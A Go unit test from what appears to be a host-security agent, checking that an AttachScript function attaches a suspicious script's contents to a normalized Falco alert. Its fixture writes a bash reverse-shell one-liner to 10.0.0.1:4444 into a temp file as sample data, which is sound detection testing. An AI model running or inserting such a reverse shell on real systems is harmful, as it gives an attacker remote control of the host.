package normalize

import (
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/hostguard/hostguard/agent/internal/falco"
)

func TestAttachScriptEndToEnd(t *testing.T) {
	p := filepath.Join(t.TempDir(), "s.sh")
	_ = os.WriteFile(p, []byte("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"), 0o644)
	o := &falco.Output{Rule: "x", Priority: "Warning", Time: time.Now(), OutputFields: map[string]interface{}{"proc.name": "bash", "proc.cmdline": "bash " + p}}
	m := Event(o, "h", "0", "1", []byte(`{}`))
	AttachScript(m)
	if m["script"] == nil {
		t.Fatalf("script not attached: %#v", m["process"])
	}
}
